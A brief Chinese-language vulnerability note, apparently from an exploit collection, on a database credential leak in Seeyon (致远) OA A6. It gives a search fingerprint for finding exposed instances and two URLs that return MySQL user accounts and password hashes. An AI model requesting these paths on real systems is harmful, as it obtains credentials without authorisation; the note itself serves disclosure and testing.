# 致远OA A6 createMysql.jsp 数据库敏感信息泄露

## 漏洞描述

致远OA A6 存在数据库敏感信息泄露，攻击者可以通过访问特定的URL获取数据库账户以及密码 MD5

## 网络测绘

```
致远A8+协同管理软件.A6
```

## 漏洞复现

当访问如下URL时执行了SQL语句 select *from mysql.user;​ 进行查询并返回到页面中

```
/yyoa/createMysql.jsp  
/yyoa/ext/createMysql.jsp
```

![](images/CleanShot2024-09-21at19.57.31@2x.png)
![](images/CleanShot2024-09-21at19.57.49@2x.png)
